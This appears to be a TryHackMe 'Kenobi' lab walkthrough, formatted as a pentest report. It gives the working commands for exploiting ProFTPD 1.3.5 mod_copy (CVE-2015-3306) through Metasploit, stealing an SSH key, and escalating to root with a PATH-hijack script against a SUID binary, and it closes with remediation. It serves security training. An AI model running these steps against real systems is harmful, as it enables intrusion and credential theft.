# Kenobi — TryHackMe

**Category:** Linux Exploitation / Samba & ProFTPD | **Difficulty:** Easy | **Type:** Walkthrough Room

---

## 1. Executive Summary

Kenobi is a Star Wars-themed room exercising exploitation of a legacy Samba service and a backdoored ProFTPD build, followed by `PATH`-hijacking privilege escalation. The chain: SMB share enumeration → anonymous FTP → ProFTPD 1.3.5 `mod_copy` arbitrary file copy → SSH key theft → local privesc via a SUID binary with an insecure `PATH`.

**Overall risk: Critical** — anonymous access to multiple services chained directly to root.

## 2. Scope & Methodology
- Service enumeration (`nmap`)
- SMB share enumeration (`smbclient`, `smbmap`)
- FTP banner-grab and CVE lookup (`searchsploit`)
- ProFTPD `mod_copy` exploitation (Metasploit or manual)
- SSH key exfiltration, SUID `PATH` hijack privesc

## 3. Technical Walkthrough

### Recon
```bash
nmap -sV -sC -p- <TARGET_IP>
```
Expected: 21 (ProFTPD), 22 (SSH), 139/445 (Samba), 111/2049 (NFS/rpcbind).

### SMB Enumeration
```bash
smbclient -L //<TARGET_IP>/ -N
smbmap -H <TARGET_IP>
```
An `anonymous` share exposes a binary (commonly `proftpd`), confirming the FTP service version.

### FTP Version Identification
```bash
nc -nv <TARGET_IP> 21
```
Banner returns `ProFTPD 1.3.5`, vulnerable to CVE-2015-3306 (`mod_copy` unauthenticated arbitrary file copy).

### Exploitation
```bash
searchsploit proftpd 1.3.5
```
Using the `mod_copy` SITE CPFR/CPTO commands to copy the target's `authorized_keys`-writable path, or via Metasploit:
```
msfconsole
use exploit/unix/ftp/proftpd_modcopy_exec
set RHOSTS <TARGET_IP>
set SITEPATH /var/www/html
run
```
This yields command execution / a web shell as `www-data`, or is used to copy `id_rsa` from `/home/kenobi/.ssh/` to a web-readable location:
```bash
curl http://<TARGET_IP>/id_rsa
chmod 600 id_rsa
ssh -i id_rsa kenobi@<TARGET_IP>
```

### Privilege Escalation
```bash
find / -perm -4000 2>/dev/null
```
Reveals a custom SUID binary (`/usr/bin/menu`) that calls `curl`/`uname`/`ifconfig` without an absolute path.
```bash
echo -e '#!/bin/bash\n/bin/bash -p' > /tmp/curl
chmod +x /tmp/curl
export PATH=/tmp:$PATH
/usr/bin/menu
```
Selecting the option that invokes the hijacked binary spawns a root shell.

## 4. Findings

| # | Finding | Severity | CVSS 3.1 (approx.) |
|---|---|---|---|
| F1 | Anonymous SMB share with sensitive binaries | Medium | 5.3 |
| F2 | ProFTPD 1.3.5 unauthenticated RCE (CVE-2015-3306) | Critical | 9.8 |
| F3 | SSH private key exposed via arbitrary file copy | High | 8.6 |
| F4 | SUID binary with relative-path command execution | Critical | 8.4 |

## 5. Remediation
1. Patch ProFTPD to a maintained version; disable `mod_copy` if unused.
2. Remove anonymous SMB access; audit shared files for credential material.
3. Never store copyable private keys in web-servable paths.
4. Use absolute paths for all binaries invoked from SUID programs; avoid custom SUID tooling where possible.

## 6. Skills Demonstrated
CVE research and exploitation, Metasploit module usage, SSH key theft via file-copy primitives, `PATH` hijacking against SUID binaries.
